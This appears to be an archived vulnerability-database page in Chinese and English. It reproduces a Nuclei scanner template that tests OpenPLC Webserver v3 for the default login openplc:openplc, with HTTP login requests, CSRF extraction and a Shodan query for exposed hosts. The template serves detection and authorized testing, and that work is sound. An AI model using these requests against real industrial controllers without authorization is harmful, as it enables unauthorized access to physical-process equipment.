---
title: 'openplc-default-login: OpenPLC Webserver v3 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OpenPLC Webserver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openplc/openplc-default-login.yaml
biupoc_url: https://poc.biu.life/ti/_Kl1s3rtWRSXOii-3c4LWzswAlbYmcYkuY5-STW6cP6cOB6tbJaTNgYsFlxhmDkyUt9qe-PmMwNi9CjRIco7MM43VO6zkiYRmHEJ4A
references:
- https://github.com/machevalia/OpenPLC-CVE-2021-31630-RCE
- https://openplcproject.github.io/runtime/raspberry-pi/
- https://www.brunorochamoura.com/posts/wifinetictwo/
- https://github.com/openplcproject/openplcproject.github.io/blob/master/runtime/windows/index.md
- https://www.exploit-db.com/exploits/49803
- https://alhasawi.medium.com/ot-lab-hacking-openplc-c60c79c226ae
- https://plcprogramming.io/openplc/troubleshooting
- https://openplc.discussion.community/post/cannot-login-with-login-password-11874352
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/openplc/openplc-default-login.yaml
- https://openplcproject.github.io/
---

# openplc-default-login: OpenPLC Webserver v3 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_Kl1s3rtWRSXOii-3c4LWzswAlbYmcYkuY5-STW6cP6cOB6tbJaTNgYsFlxhmDkyUt9qe-PmMwNi9CjRIco7MM43VO6zkiYRmHEJ4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenPLC Webserver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Identifies default credentials (openplc:openplc) on OpenPLC Webserver v3, allowing unauthorized access to the web interface.

## PoC

```yaml
id: openplc-default-login

info:
  name: OpenPLC Webserver v3 - Default Login
  author: machevalia,shriyanss
  severity: high
  description: |
    Identifies default credentials (openplc:openplc) on OpenPLC Webserver v3, allowing unauthorized access to the web interface.
  metadata:
    verified: true
    max-request: 2
    shodan-query: html:"OpenPLC"
  tags: openplc,default-login,iot,vuln

variables:
  username: "openplc"
  password: "openplc"

flow: http(1) || http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&csrf_token={{csrf}}

      - |
        GET /dashboard HTTP/1.1
        Host: {{Hostname}}

    redirects: true
    max-redirects: 3

    extractors:
      - type: regex
        name: csrf
        part: body
        group: 1
        regex:
          - '(?i)<input[^>]+name=["'']csrf_token["''][^>]*value=["'']([^"'']+)["'']'
          - '(?i)<input[^>]+value=["'']([^"'']+)["''][^>]*name=["'']csrf_token["'']'
        internal: true

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - "Dashboard"
          - "Runtime Logs"
          - "Logout</p>"
        condition: and

      - type: status
        status:
          - 200

  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}

      - |
        GET /dashboard HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "Dashboard"
          - "Runtime Logs"
          - "Logout</p>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f0ddad8436e9aa9bf889a4dd2e5c22f0d4899086e99c14613bfad07172fffe9902206a97b36bb9a44de01a2fa686779ab77cdbc7fc6ecd9306d2624e62874746f071:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openplc-default-login-openplc-webserver-v3-default-login.yaml`](../../pocs/2025/2025_openplc-default-login-openplc-webserver-v3-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openplc/openplc-default-login.yaml
- https://github.com/machevalia/OpenPLC-CVE-2021-31630-RCE
- https://openplcproject.github.io/runtime/raspberry-pi/
- https://www.brunorochamoura.com/posts/wifinetictwo/
- https://github.com/openplcproject/openplcproject.github.io/blob/master/runtime/windows/index.md
- https://www.exploit-db.com/exploits/49803
- https://alhasawi.medium.com/ot-lab-hacking-openplc-c60c79c226ae
- https://plcprogramming.io/openplc/troubleshooting
- https://openplc.discussion.community/post/cannot-login-with-login-password-11874352
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/openplc/openplc-default-login.yaml
- https://openplcproject.github.io/
